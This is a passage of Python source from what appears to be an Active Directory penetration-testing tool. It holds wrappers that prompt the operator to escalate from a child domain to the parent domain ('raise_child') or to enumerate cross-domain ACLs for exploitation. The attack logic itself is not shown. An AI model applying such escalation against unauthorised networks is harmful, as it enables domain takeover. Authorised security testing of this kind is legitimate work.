        telemetry.capture_exception(e)
        print_error("Error executing raise_child.")
        print_exception(show_locals=False, exception=e)
        return None


def run_enum_cross_domain_acl(shell: Any, *, domain: str) -> None:
    """Enumerate cross-domain ACLs and show options to exploit them."""
    shell.enumerate_user_aces(domain, "", "", cross_domain=True)


def ask_for_enum_cross_domain_acl(shell: Any, *, domain: str) -> None:
    """Ask if you want to attempt to enumerate ACLs from this domain to other domains."""
    # Only prompt if there is at least one other domain configured
    if not any(d != domain for d in shell.domains):
        return

    marked_domain = mark_sensitive(domain, "domain")
    respuesta = _prompt_events.ask_as("privileges.enum_cross_domain_acl", Confirm.ask)(
        f"Do you want to attempt to enumerate the ACLs from domain {marked_domain} to other domains?"
    )
    if respuesta:
        run_enum_cross_domain_acl(shell, domain=domain)


def ask_for_raise_child(
    shell: Any, *, domain: str, username: str, password: str
) -> None:
    """Ask if you want to attempt to escalate from the child domain to the parent domain."""
    # Only prompt if domain is a subdomain of a configured parent domain
    parts = domain.split(".", 1)
    if len(parts) < 2 or parts[1] not in shell.domains:
        return

    marked_domain = mark_sensitive(domain, "domain")
    respuesta = _prompt_events.ask_as("privileges.raise_child", Confirm.ask)(
        f"Do you want to attempt to escalate from the child domain {marked_domain} to the parent domain?"
    )
    if respuesta:
        run_raise_child(shell, domain=domain, username=username, password=password)
    else:
        ask_for_enum_cross_domain_acl(shell, domain=domain)


def run_raise_child_command(shell: Any, args: str) -> None:
    """
    Process the command to raise the child domain to the parent domain level.

    Args:
        shell: The shell instance
        args: A string containing the domain, user, and password separated by spaces.

    Usage:
        raise_child <domain> <user> <password>

    The function splits the input string into components, validates the correct number of arguments,
    and then calls the `run_raise_child` function with the provided domain, user, and password.
    """
    args_list = args.split()
    if len(args_list) != 3:
        print_error("Usage: raise_child <domain> <user> <password>")
        return
    domain, username, password = args_list
    run_raise_child(shell, domain=domain, username=username, password=password)
